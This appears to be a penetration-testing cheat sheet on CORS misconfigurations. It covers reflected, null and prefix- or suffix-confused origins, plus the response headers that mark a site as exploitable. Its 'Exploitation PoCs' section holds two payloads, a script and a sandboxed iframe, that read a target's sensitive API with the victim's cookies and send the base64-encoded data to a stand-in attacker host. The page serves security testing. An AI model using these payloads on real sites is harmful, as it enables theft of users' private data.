---
title: "CORS Cheat Sheet: Origin Validation and Credential Checks"
description: >-
  CORS testing examples for reflected origins, null origins, credentialed requests, preflight headers and browser-based exploitation proofs.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# CORS

## CORS — Cheat Sheet

{% hint style="info" %}
**What is CORS?**

Cross-Origin Resource Sharing controls which external origins may read responses in a browser. A misconfiguration becomes sensitive when an untrusted origin can read data that should remain restricted; reflected headers alone do not establish that impact.
{% endhint %}

<details open>

<summary>Origin Reflection Tests</summary>

{% code title="Reflected origin test" overflow="wrap" %}
```http
Origin: https://evil.com → check if Access-Control-Allow-Origin echoes it
```
{% endcode %}

{% code title="Null origin test" overflow="wrap" %}
```http
Origin: null → check if null origin is allowed
```
{% endcode %}

{% code title="Subdomain suffix confusion" overflow="wrap" %}
```http
Origin: https://trusted.com.evil.com → subdomain suffix match
```
{% endcode %}

{% code title="Domain prefix confusion" overflow="wrap" %}
```http
Origin: https://eviltrusted.com → prefix match
```
{% endcode %}

{% code title="Credentials + reflected origin = critical" overflow="wrap" %}
```text
Check if Access-Control-Allow-Credentials: true with reflected origin
```
{% endcode %}

</details>

<details open>

<summary>Exploitation PoCs</summary>

{% code title="Steal data via reflected origin" overflow="wrap" %}
```html
<script>fetch("https://TARGET/api/sensitive",{credentials:"include"}).then(r=>r.text()).then(d=>fetch("https://ATTACKER/log?d="+btoa(d)))</script>
```
{% endcode %}

{% code title="Null origin exploit via sandboxed iframe" overflow="wrap" %}
```html
<iframe sandbox="allow-scripts" srcdoc="<script>fetch('https://TARGET/api/sensitive',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://ATTACKER/log?d='+btoa(d)))</script>"></iframe>
```
{% endcode %}

{% code title="Subdomain takeover → CORS exploit chain" overflow="wrap" %}
```text
Host PoC on subdomain of trusted domain if wildcard CORS configured
```
{% endcode %}

</details>

<details open>

<summary>Detection Headers</summary>

{% code title="Wildcard — no credential theft possible" overflow="wrap" %}
```http
Access-Control-Allow-Origin: *
```
{% endcode %}

{% code title="Invalid but some servers misconfigure" overflow="wrap" %}
```http
Access-Control-Allow-Origin: * + Allow-Credentials: true
```
{% endcode %}

{% code title="CRITICAL — full credential theft" overflow="wrap" %}
```http
Access-Control-Allow-Origin: <reflected> + Allow-Credentials: true
```
{% endcode %}

{% code title="Null origin with credentials — exploitable" overflow="wrap" %}
```http
Access-Control-Allow-Origin: null + Allow-Credentials: true
```
{% endcode %}

{% code title="Safe — no CORS misconfiguration" overflow="wrap" %}
```text
No ACAO header → not vulnerable to CORS attacks
```
{% endcode %}

</details>
